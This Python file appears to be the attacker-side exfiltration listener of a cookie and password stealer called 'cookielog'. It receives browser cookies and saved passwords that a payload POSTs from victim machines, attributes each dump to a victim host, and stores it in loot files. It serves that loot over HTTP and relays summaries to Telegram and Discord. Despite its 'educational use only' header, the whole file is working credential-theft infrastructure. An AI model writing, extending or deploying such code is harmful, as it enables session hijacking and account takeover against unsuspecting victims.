#!/usr/bin/env python3
"""listen.py — HTTP server that receives cookies exfiltrated by the payload.
Run on the attacker side:  python listen.py [port] [options]

  EDUCATIONAL USE ONLY — FOR SECURITY RESEARCH AND TRAINING

  This is offensive security tooling. Only use on systems you own or are
  explicitly authorized to test. Unauthorized use is illegal.

The payload (when infected with the C2 URL) makes an HTTP POST with JSON in the
Cookie-Editor format (directly importable in the browser via the Cookie-Editor extension).

Output:
  cookies_recv.json  — cumulative collection (dedup)
  cookies_recv.txt   — Netscape format (importable in curl/wget)
  stdout             — per-domain summary

Relay options (re-send received cookies to a second channel):
  --telegram <bot_token>:<chat_id>   Forward summary to Telegram Bot API
  --discord <webhook_url>            Forward summary to Discord webhook
  --email <addr>                     (future) Forward via email
"""
import json, os, sys, time, socket, socketserver, ssl, threading, urllib.error, urllib.request, urllib.parse
from http.server import HTTPServer, BaseHTTPRequestHandler

from cklog import coverage as coveragelib
from cklog import loot as lootlib
from cklog import log as loglib

HERE   = os.path.dirname(os.path.abspath(__file__))
LOOT   = os.path.join(HERE, "loot")
os.makedirs(LOOT, exist_ok=True)
JLOG   = loglib.JsonLogger(os.path.join(LOOT, "listener.jsonl"))

# Output files -- separated by type:
#   all_cookies.json -- actual browser cookies only (no passwords)
#   all_cookies.txt -- Netscape format of the above
#   passwords.json -- extracted passwords with _username field
#   passwords.txt -- readable text: domain | username | password
#   session_cookies.json -- session-only cookies (expirationDate == 0, no passwords)
#   session_cookies.txt -- Netscape format of the above
JSONF       = os.path.join(LOOT, "all_cookies.json")
TXTF        = os.path.join(LOOT, "all_cookies.txt")
PWD_JSONF   = os.path.join(LOOT, "passwords.json")
PWD_TXTF    = os.path.join(LOOT, "passwords.txt")
SESS_JSONF  = os.path.join(LOOT, "session_cookies.json")
SESS_TXTF   = os.path.join(LOOT, "session_cookies.txt")

# Parse args: port, --bind addr, --tls-cert PEM, --tls-key PEM, --telegram token:chat, --discord webhook.
PORT = 8080
BIND = "0.0.0.0"
TELEGRAM = None  # "bot_token:chat_id"
DISCORD = None  # Webhook URL
TLS_CERT = None
TLS_KEY = None
LOOT_DIR = None  # selftest override, keeps the real loot/ collection untouched

args = sys.argv[1:]
i = 0
while i < len(args):
    a = args[i]
    if a == "--telegram" and i + 1 < len(args):
        TELEGRAM = args[i + 1]; i += 2
    elif a == "--discord" and i + 1 < len(args):
        DISCORD = args[i + 1]; i += 2
    elif a == "--bind" and i + 1 < len(args):
        BIND = args[i + 1]; i += 2
    elif a == "--loot" and i + 1 < len(args):
        LOOT_DIR = args[i + 1]; i += 2
    elif a == "--tls-cert" and i + 1 < len(args):
        TLS_CERT = args[i + 1]; i += 2
    elif a == "--tls-key" and i + 1 < len(args):
        TLS_KEY = args[i + 1]; i += 2
    elif not a.startswith("--"):
        PORT = int(a); i += 1
    else:
        i += 1

if LOOT_DIR:
    LOOT = LOOT_DIR
    os.makedirs(LOOT, exist_ok=True)
    JLOG = loglib.JsonLogger(os.path.join(LOOT, "listener.jsonl"))
    JSONF = os.path.join(LOOT, "all_cookies.json")
    TXTF = os.path.join(LOOT, "all_cookies.txt")
    PWD_JSONF = os.path.join(LOOT, "passwords.json")
    PWD_TXTF = os.path.join(LOOT, "passwords.txt")
    SESS_JSONF = os.path.join(LOOT, "session_cookies.json")
    SESS_TXTF = os.path.join(LOOT, "session_cookies.txt")

if bool(TLS_CERT) != bool(TLS_KEY):
    sys.exit("[-] --tls-cert and --tls-key must be given together")

TLS_CONTEXT = None
if TLS_CERT:
    TLS_CONTEXT = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    TLS_CONTEXT.minimum_version = ssl.TLSVersion.TLSv1_2
    TLS_CONTEXT.load_cert_chain(TLS_CERT, TLS_KEY)


class HTTPServerV4(socketserver.ThreadingMixIn, HTTPServer):
    """Force IPv4 — HTTPServer default may resolve 0.0.0.0 to IPv6 on Windows.
    ThreadingMixIn: the Telegram/Discord relay runs inside do_POST and can block
    for 10s; a single-threaded server stalled concurrent payload POSTs."""
    address_family = socket.AF_INET
    daemon_threads = True
    tls_context = None

    def server_bind(self):
        """Override to skip socket.getfqdn() — it does a reverse DNS lookup on the
        bind address (0.0.0.0) which takes 4+ seconds on Windows, delaying listen()
        and causing the payload's HTTP connect to fail with WSAECONNREFUSED (10061)."""
        # TCPServer.server_bind does: setsockopt + bind + getsockname (no DNS).
        socketserver.TCPServer.server_bind(self)
        host, port = self.server_address[:2]
        self.server_name = socket.gethostname()  # local, no network lookup
        self.server_port = port

    def process_request_thread(self, request, client_address):
        """TLS handshake in the worker thread, not in accept(). A client that
        connects and stalls mid-handshake must not block the next POST."""
        if self.tls_context is not None:
            try:
                request = self.tls_context.wrap_socket(request, server_side=True)
            except (ssl.SSLError, OSError) as ex:
                print("[-] TLS handshake failed from %s: %s" % (client_address[0], ex))
                try:
                    request.close()
                except OSError:
                    pass
                return
        try:
            self.finish_request(request, client_address)
        except Exception:
            self.handle_error(request, client_address)
        finally:
            self.shutdown_request(request)


def load_existing():
    if os.path.exists(JSONF):
        try:
            with open(JSONF, encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            pass
    return []


def load_json(path):
    """Read one of the split output files. Passwords and session live in their
    own files -- reading all_cookies.json for them always returned []."""
    return lootlib.load_json(path)


def merge(old, new):
    """Dedup on identity, not just domain+name+path.

    The old key collapsed every saved login of a domain into one (all of them
    are name='password', path='/'), and cross-profile cookies overwrote each
    other. browser/profile/_username/receiving-host are part of the identity.
    """
    return lootlib.merge(old, new, replace=True)


# ------------------------------------------------------------------ Relay channels

def telegram_preflight(token):
    """getMe once at startup. A revoked/placeholder key is dropped here instead of
    failing a POST per victim into a console nobody watches."""
    if not token:
        return None
    if ":" not in token:
        print("[-] telegram: expected bot_token:chat_id -- relay disabled")
        return None
    bot = token.rsplit(":", 1)[0]
    try:
        with urllib.request.urlopen("https://api.telegram.org/bot%s/getMe" % bot, timeout=8) as r:
            data = json.loads(r.read().decode("utf-8", "replace"))
        if data.get("ok"):
            print("[listen] relay: Telegram @%s" % ((data.get("result") or {}).get("username") or "bot"))
            return token
        print("[-] telegram: %s -- relay disabled" % (data.get("description") or "not ok"))
        return None
    except urllib.error.HTTPError as ex:
        body = ""
        try:
            body = json.loads(ex.read().decode("utf-8", "replace")).get("description", "")
        except Exception:
            pass
        print("[-] telegram: %s (HTTP %d) -- relay disabled" % (body or "rejected", ex.code))
        return None
    except Exception as ex:
        print("[!] telegram: could not verify (%s) -- relay kept" % ex.__class__.__name__)
        return token


def relay_telegram(cookies):
    """Forward a summary of received cookies to Telegram Bot API."""
    if not TELEGRAM:
        return
    try:
        # Parse "bot_token:chat_id"
        parts = TELEGRAM.rsplit(":", 1)
        if len(parts) != 2:
            print("[-] telegram: invalid format, expected bot_token:chat_id")
            return
        bot_token, chat_id = parts
        # Build summary
        domains = {}
        for c in cookies:
            d = c.get("domain", "?")
            domains[d] = domains.get(d, 0) + 1
        top = sorted(domains.items(), key=lambda kv: -kv[1])[:15]
        msg = "cookielog: %d cookies received\n\nTop domains:\n" % len(cookies)
        for d, n in top:
            msg += "  %4d  %s\n" % (n, d)
        msg += "\nFull JSON: loot/all_cookies.json"

        url = "https://api.telegram.org/bot%s/sendMessage" % bot_token
        data = urllib.parse.urlencode({
            "chat_id": chat_id,
            "text": msg,
        }).encode()
        req = urllib.request.Request(url, data=data)
        urllib.request.urlopen(req, timeout=10)
        print("[+] telegram: summary sent (%d cookies)" % len(cookies))
    except Exception as ex:
        print("[-] telegram relay failed: %s" % ex)


def relay_discord(cookies):
    """Forward a summary of received cookies to a Discord webhook."""
    if not DISCORD:
        return
    try:
        domains = {}
        for c in cookies:
            d = c.get("domain", "?")
            domains[d] = domains.get(d, 0) + 1
        top = sorted(domains.items(), key=lambda kv: -kv[1])[:15]
        desc = "cookielog: **%d cookies** received\n\nTop domains:\n" % len(cookies)
        for d, n in top:
            desc += "`%4d`  %s\n" % (n, d)

        payload = json.dumps({"content": desc[:1900]}).encode()  # Discord 2000 char limit
        req = urllib.request.Request(DISCORD, data=payload,
                                     headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10)
        print("[+] discord: summary sent (%d cookies)" % len(cookies))
    except Exception as ex:
        print("[-] discord relay failed: %s" % ex)


SAVE_LOCK = threading.Lock()

def write_json(rows):
    lootlib.write_json(JSONF, rows)


def expiry(c):
    """Payload writes expirationDate; cookielog.py writes expires. Never throw
    on a malformed value -- one bad record would abort the whole POST."""
    return lootlib.expiry(c)


def write_txt(rows):
    lootlib.write_txt(TXTF, rows)


def filter_session(rows):
    """Return only real session cookies (no expiry, excluding passwords)."""
    return lootlib.filter_session(rows)

def filter_passwords(rows):
    """Return only password entries (name == 'password')."""
    return lootlib.filter_passwords(rows)

def filter_cookies(rows):
    """Return only actual cookies (name != 'password')."""
    return lootlib.filter_cookies(rows)


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        """Serve cookie files: /all (json), /passwords (json), /session (json), / (summary)"""
        if self.path == "/health":
            # Used by auto.py to prove ingest is alive before infecting.
            rows = load_existing()
            data = json.dumps({"ok": True, "records": len(rows),
                               "passwords": len(load_json(PWD_JSONF)),
                               "session": len(load_json(SESS_JSONF)),
                               "coverage": len(coveragelib.load_all(LOOT)),
                               "files": [JSONF, PWD_JSONF, SESS_JSONF]}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        elif self.path == "/session":
            sess = load_json(SESS_JSONF)
            data = json.dumps(sess, ensure_ascii=False, indent=1).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        elif self.path == "/passwords":
            pwds = load_json(PWD_JSONF)
            data = json.dumps(pwds, ensure_ascii=False, indent=1).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        elif self.path == "/coverage":
            rows = coveragelib.load_all(LOOT)
            data = json.dumps(rows, ensure_ascii=False, indent=1).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        elif self.path == "/all" or self.path == "/cookies":
            rows = load_existing()
            data = json.dumps(rows, ensure_ascii=False, indent=1).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
        else:
            # Summary page
            rows = load_existing()
            all_cookies = filter_cookies(rows)
            passwords = filter_passwords(rows)
            sess = filter_session(all_cookies)
            domains = {}
            for c in all_cookies:
                d = c.get("domain", "?")
                domains[d] = domains.get(d, 0) + 1
            top = sorted(domains.items(), key=lambda kv: -kv[1])[:20]
            html = "<html><body style='font-family:monospace;background:#1a1a1a;color:#d4d4d4'>"
            html += "<h2 style='color:#4a9eff'>cookielog -- listener</h2>"
            html += "<p>Cookies: <b>%d</b> (%d session) | Passwords: <b>%d</b></p>" % (
                len(all_cookies), len(sess), len(passwords))
            html += "<p>Endpoints: <a href='/all' style='color:#4a9eff'>/all</a> | "
            html += "<a href='/passwords' style='color:#4a9eff'>/passwords</a> | "
            html += "<a href='/session' style='color:#4a9eff'>/session</a></p>"
            html += "<table><tr><th>Count</th><th>Domain</th></tr>"
            for d, n in top:
                html += "<tr><td>%d</td><td>%s</td></tr>" % (n, d)
            html += "</table></body></html>"
            data = html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

    def do_POST(self):
        with SAVE_LOCK:
            self._do_post_locked()

    def _do_post_locked(self):
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        if length < 0 or length > 32 * 1024 * 1024:
            self.send_response(413)
            self.end_headers()
            self.wfile.write(b"body too large")
            print("[-] rejected POST with bad Content-Length: %d" % length)
            return
        body = self.rfile.read(length) if length > 0 else b"[]"
        if length > 0 and len(body) != length:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"short body")
            print("[-] rejected POST: declared %d bytes, received %d" % (length, len(body)))
            return
        try:
            payload = json.loads(body.decode("utf-8"))
        except Exception as ex:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b"bad json")
            print("[-] invalid UTF-8 or JSON (%d bytes): %s" % (length, ex))
            return

        # Two wire shapes: a bare list (all current payloads) and the stage-2
        # envelope {"records": [...], "coverage": {...}}.
        coverage = None
        if isinstance(payload, dict):
            coverage = payload.get("coverage")
            cookies = payload.get("records") or payload.get("cookies") or []
        else:
            cookies = payload
        if not isinstance(cookies, list):
            cookies = [cookies]
        named = [c for c in cookies if isinstance(c, dict) and c.get("name")]
        if len(named) != len(cookies):
            print("[-] dropped %d unnamed or non-object row(s)" % (len(cookies) - len(named)))
        cookies = named
        if not cookies:
            # A bare empty list is a valid empty dump from the payload; a dict
            # without records is a malformed envelope and must not be written.
            status = 200 if isinstance(payload, list) else 400
            self.send_response(status)
            self.end_headers()
            self.wfile.write(b"ok" if status == 200 else b"no cookie rows")
            return

        # Attribute this dump to the victim that sent it (payload sends the
        # computer name; fall back to the socket peer).
        peer = self.client_address[0] if self.client_address else "?"
        victim = (self.headers.get("X-CookieLog-Host") or peer).strip()[:64]
        for c in cookies:
            c["_host"] = victim

        # Merge with existing collection
        # Passwords are filtered out of all_cookies.json before it is written,
        # so fold them back in or a later POST silently drops earlier ones.
        old = load_existing() + load_json(PWD_JSONF)
        alls = merge(old, cookies)

        # Split into categories
        all_cookies = filter_cookies(alls)
        passwords   = filter_passwords(alls)
        sess_all    = filter_session(all_cookies)

        # Write all cookies (no passwords).
        write_json(all_cookies)
        write_txt(all_cookies)

        # Write passwords separately
        with open(PWD_JSONF, "w", encoding="utf-8") as f:
            json.dump(passwords, f, ensure_ascii=False, indent=1)
        pwd_lines = ["# cookielog — extracted passwords"]
        for c in passwords:
            user = c.get("_username") or ""
            pwd_lines.append("%s\t%s\t%s" % (c.get("domain", ""), user, c.get("value") or ""))
        with open(PWD_TXTF, "w", encoding="utf-8") as f:
            f.write("\n".join(pwd_lines) + "\n")

        # Write session-only cookies (no passwords).
        with open(SESS_JSONF, "w", encoding="utf-8") as f:
            json.dump(sess_all, f, ensure_ascii=False, indent=1)
        sess_lines = ["# Netscape HTTP Cookie File (session only)"]
        for c in sess_all:
            d = c.get("domain", "")
            if not d.startswith("."):
                d = "." + d
            sess_lines.append("\t".join([
                d, "TRUE", c.get("path") or "/",
                "TRUE" if c.get("secure") else "FALSE",
                "0", c.get("name", ""), c.get("value") or ""
            ]))
        with open(SESS_TXTF, "w", encoding="utf-8") as f:
            f.write("\n".join(sess_lines) + "\n")

        # Coverage manifest: what the collector looked at and what it missed.
        # Written next to the loot so a 960-cookie run can be read as 60% or 95%.
        if coverage is not None:
            m = coveragelib.manifest(coverage, host=victim)
            coveragelib.append(LOOT, m)
            print("[coverage] %s" % coveragelib.summarize(m))

        # summary
        top = {}
        new_pwds = 0
        for c in cookies:
            d = c.get("domain", "?")
            top[d] = top.get(d, 0) + 1
            if c.get("name") == "password":
                new_pwds += 1

        JLOG.info(event="post_received", victim=victim, records=len(cookies),
                  passwords=new_pwds, total_cookies=len(all_cookies),
                  total_passwords=len(passwords), domains=len(top))

        print("\n[+] %d entries received from %s (%d passwords) | total: %d cookies, %d passwords, %d session" % (
            len(cookies), victim, new_pwds, len(all_cookies), len(passwords), len(sess_all)))
        print("    -> %s (%d bytes, %d cookies)" % (JSONF, os.path.getsize(JSONF), len(all_cookies)))
        print("    -> %s (%d passwords)" % (PWD_JSONF, len(passwords)))
        print("    -> %s (%d session cookies)" % (SESS_JSONF, len(sess_all)))
        for d, n in sorted(top.items(), key=lambda kv: -kv[1])[:15]:
            print("      %5d  %s" % (n, d))

        # Relay to Telegram / Discord (if configured).
        relay_telegram(cookies)
        relay_discord(cookies)

        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        pass  # Silent (we use our own prints above)


def main():
    scheme = "https" if TLS_CONTEXT else "http"
    print("[listen] exfiltration server on %s:%d (%s, Ctrl+C to stop)" % (BIND, PORT, scheme.upper()))
    print("[listen] cookies:  %s + %s" % (JSONF, TXTF))
    print("[listen] passwords: %s + %s" % (PWD_JSONF, PWD_TXTF))
    print("[listen] session:   %s + %s" % (SESS_JSONF, SESS_TXTF))
    print("[listen] web UI: %s://localhost:%d/  (endpoints: /all /passwords /session /coverage)" % (scheme, PORT))
    print("[listen] health: %s://localhost:%d/health" % (scheme, PORT))
    if TLS_CONTEXT:
        print("[listen] TLS: cert=%s key=%s (min TLS 1.2)" % (TLS_CERT, TLS_KEY))
    if BIND in ("127.0.0.1", "localhost"):
        print("[listen] loopback-only: use a local tunnel or test client; no inbound firewall rule needed")
    else:
        try:
            from c2auth import local_lan_ip
            lan = local_lan_ip()
            if not lan.startswith("127."):
                print("[listen] LAN:    %s://%s:%d/   <- put this in --c2" % (scheme, lan, PORT))
                print("[listen] if the victim is on another machine, Windows Firewall must")
                print("[listen] allow inbound TCP %d (auto.py adds the rule when run as admin)." % PORT)
        except Exception:
            pass
    print("[listen] format: Cookie-Editor JSON (browser-importable)")
    global TELEGRAM
    TELEGRAM = telegram_preflight(TELEGRAM)
    if DISCORD:
        print("[listen] relay: Discord -> %s" % (DISCORD.split("/api/")[0] if "/api/" in DISCORD else DISCORD[:30]))
    server = HTTPServerV4((BIND, PORT), Handler)
    server.tls_context = TLS_CONTEXT
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[listen] stopped")
        server.server_close()


if __name__ == "__main__":
    main()
